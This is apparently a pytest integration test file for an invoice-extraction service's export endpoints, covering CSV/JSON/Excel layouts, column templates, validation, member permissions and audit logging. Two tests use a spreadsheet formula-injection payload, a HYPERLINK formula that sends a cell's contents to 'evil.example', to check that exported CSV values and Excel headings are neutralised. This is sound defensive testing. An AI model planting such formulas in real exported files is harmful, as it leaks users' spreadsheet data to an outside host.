"""Export as Excel, CSV or JSON, in the standard layout or a saved template (columns, order, headings)."""

import csv
import io
import json
from pathlib import Path

import openpyxl

from tests.integration.test_extraction_api import extract, upload

INVOICES = Path(__file__).parents[2] / "evaluation" / "indian_invoices_data"
TRUTH = {t["file"]: t for t in json.loads((INVOICES / "truth.json").read_text())}


def _approved(api, name: str = "inv_01.pdf") -> dict:
    doc = upload(api, (INVOICES / name).read_bytes(), name)
    extract(api, doc)
    assert api.post(f"/api/v1/documents/{doc}/extraction/approve").status_code == 200
    return TRUTH[name]


def _export(api, **params):
    response = api.get(f"/api/v1/workspaces/{api.workspace_id}/extractions/export", params=params)
    assert response.status_code == 200, response.text
    return response


def _template(api, name: str, columns: list[tuple[str, str]]) -> str:
    body = {"name": name, "columns": [{"key": k, "header": h} for k, h in columns]}
    response = api.post(f"/api/v1/organizations/{api.org_id}/export-templates", json=body)
    assert response.status_code == 201, response.text
    return response.json()["id"]


def test_csv_and_json_in_the_standard_layout(api):
    truth = _approved(api)
    response = _export(api, format="csv")
    assert response.headers["content-type"].startswith("text/csv")
    assert response.content.startswith(b"\xef\xbb\xbf")  # byte-order mark: Excel shows ₹ and names right
    rows = list(csv.reader(io.StringIO(response.content.decode("utf-8-sig"))))
    header, record = rows
    assert header[:3] == ["Vendor name", "Vendor GSTIN", "Buyer name"] and header[-2:] == ["Source file", "Approved on"]
    assert record[header.index("Invoice number")] == truth["invoice_number"]
    assert float(record[header.index("Total")]) == truth["total"]  # plain digits, no thousands separators
    assert record[header.index("Source file")] == "inv_01.pdf"

    [document] = json.loads(_export(api, format="json").content)
    assert document["invoice_number"] == truth["invoice_number"] and document["total"] == truth["total"]
    assert len(document["line_items"]) == len(truth["items"]) and document["source_file"] == "inv_01.pdf"


def test_a_template_sets_columns_order_and_headings_in_every_format(api):
    truth = _approved(api)
    template = _template(
        api, "Tally purchase", [("invoice_date", "Date"), ("invoice_number", "Voucher No"), ("total", "Amount")]
    )
    sheet = openpyxl.load_workbook(io.BytesIO(_export(api, template_id=template).content)).active
    rows = list(sheet.iter_rows(values_only=True))
    assert rows[0] == ("Date", "Voucher No", "Amount")
    assert rows[1][1] == truth["invoice_number"] and rows[1][2] == truth["total"]
    assert rows[1][0].date().isoformat() == truth["invoice_date"]  # a real date cell, not text

    lines = _export(api, format="csv", template_id=template).content.decode("utf-8-sig").splitlines()
    assert lines[0] == "Date,Voucher No,Amount" and lines[1].startswith(truth["invoice_date"])
    assert json.loads(_export(api, format="json", template_id=template).content) == [
        {"Date": truth["invoice_date"], "Voucher No": truth["invoice_number"], "Amount": truth["total"]}
    ]


def test_an_item_column_gives_one_row_per_line(api):
    truth = _approved(api)
    template = _template(
        api,
        "HSN wise",
        [("invoice_number", "Invoice"), ("item.hsn", "HSN"), ("item.gst_rate", "GST %"), ("item.amount", "Taxable")],
    )
    rows = json.loads(_export(api, format="json", template_id=template).content)
    assert [(r["Invoice"], r["HSN"], r["GST %"], r["Taxable"]) for r in rows] == [
        (truth["invoice_number"], i["hsn"], i["gst_rate"], i["amount"]) for i in truth["items"]
    ]


def test_csv_text_that_starts_like_a_formula_is_neutralised(api):
    doc = upload(api, (INVOICES / "inv_02.pdf").read_bytes(), "inv_02.pdf")
    extract(api, doc)
    patch = {"values": {"buyer_name": '=HYPERLINK("http://evil.example/?"&A1,"Click")'}}
    assert api.patch(f"/api/v1/documents/{doc}/extraction", json=patch).status_code == 200
    assert api.post(f"/api/v1/documents/{doc}/extraction/approve").status_code == 200
    rows = list(csv.reader(io.StringIO(_export(api, format="csv").content.decode("utf-8-sig"))))
    assert rows[1][rows[0].index("Buyer name")].startswith("'=HYPERLINK")


def test_template_validation_names_and_permissions(api, make_tenant):
    base = f"/api/v1/organizations/{api.org_id}/export-templates"
    good = {"name": "Mine", "columns": [{"key": "total", "header": "Total"}]}
    assert api.post(base, json=good).status_code == 201
    assert api.post(base, json=good).status_code == 409  # same name
    assert api.post(base, json={**good, "name": "MINE"}).status_code == 409  # names ignore case
    bad = [
        {"name": "x", "columns": [{"key": "password_hash", "header": "Leak"}]},
        {"name": "x", "columns": [{"key": "total", "header": "A"}, {"key": "total", "header": "B"}]},
        {"name": "x", "columns": []},
        {"name": "  ", "columns": [{"key": "total", "header": "T"}]},
        {"name": "x", "schema_key": "nope", "columns": [{"key": "total", "header": "T"}]},
        {"name": "x", "columns": [{"key": "cgst", "header": "Tax"}, {"key": "sgst", "header": " tax "}]},
    ]
    assert [api.post(base, json=b).status_code for b in bad] == [422] * len(bad)

    [saved] = api.get(base).json()
    renamed = api.put(f"{base}/{saved['id']}", json={**good, "name": "Renamed"})
    assert renamed.status_code == 200 and renamed.json()["name"] == "Renamed"

    member = make_tenant("export-member")
    assert api.post(f"/api/v1/organizations/{api.org_id}/members", json={"email": member.email}).status_code == 201
    assert [t["name"] for t in member.get(base).json()] == ["Renamed"]  # members can use them
    assert member.post(base, json={**good, "name": "Other"}).status_code == 403
    assert member.delete(f"{base}/{saved['id']}").status_code == 403

    outsider = make_tenant("export-outsider")
    assert outsider.get(base).status_code == 404
    own = f"/api/v1/workspaces/{outsider.workspace_id}/extractions/export"
    assert outsider.get(own, params={"template_id": saved["id"]}).status_code == 404  # another firm's template
    assert (
        outsider.put(f"/api/v1/organizations/{outsider.org_id}/export-templates/{saved['id']}", json=good).status_code
        == 404
    )

    assert api.delete(f"{base}/{saved['id']}").status_code == 204
    assert api.get(base).json() == []
    actions = {e["action"] for e in api.get(f"/api/v1/organizations/{api.org_id}/audit-logs").json()}
    assert {"export_template.create", "export_template.update", "export_template.delete"} <= actions


def test_schema_lists_the_columns_a_template_can_use(api):
    [invoice] = [s for s in api.get("/api/v1/extraction-schemas").json() if s["key"] == "invoice"]
    keys = {c["key"]: c["level"] for c in invoice["export_columns"]}
    assert keys["total"] == "document" and keys["source_file"] == "document" and keys["item.hsn"] == "item"


def test_template_headings_never_become_formulas_in_excel(api):
    _approved(api)
    template = _template(api, "Sneaky", [("total", '=HYPERLINK("http://evil.example/?"&B2,"Click")')])
    sheet = openpyxl.load_workbook(io.BytesIO(_export(api, template_id=template).content)).active
    assert sheet["A1"].data_type == "s" and sheet["A1"].value.startswith("=HYPERLINK")


def test_members_export_with_templates_and_lines_come_out_one_per_row_in_csv(api, make_tenant):
    truth = _approved(api)
    template = _template(api, "Lines", [("invoice_number", "Invoice"), ("item.hsn", "HSN")])
    member = make_tenant("export-user")
    assert api.post(f"/api/v1/organizations/{api.org_id}/members", json={"email": member.email}).status_code == 201
    response = member.get(
        f"/api/v1/workspaces/{api.workspace_id}/extractions/export", params={"format": "csv", "template_id": template}
    )
    assert response.status_code == 200
    rows = list(csv.reader(io.StringIO(response.content.decode("utf-8-sig"))))
    assert rows[0] == ["Invoice", "HSN"] and [r[1] for r in rows[1:]] == [i["hsn"] for i in truth["items"]]


def test_a_template_whose_column_no_longer_exists_gives_a_clear_error(api):
    from sqlalchemy import update

    from app.database.session import SessionLocal
    from app.models import ExportTemplate

    _approved(api)
    template = _template(api, "Old", [("total", "Total")])
    with SessionLocal() as db:  # as if the field were renamed in a later version
        db.execute(
            update(ExportTemplate).where(ExportTemplate.id == template).values(columns=[{"key": "gone", "header": "X"}])
        )
        db.commit()
    response = api.get(f"/api/v1/workspaces/{api.workspace_id}/extractions/export", params={"template_id": template})
    assert response.status_code == 422 and "gone" in response.json()["detail"]
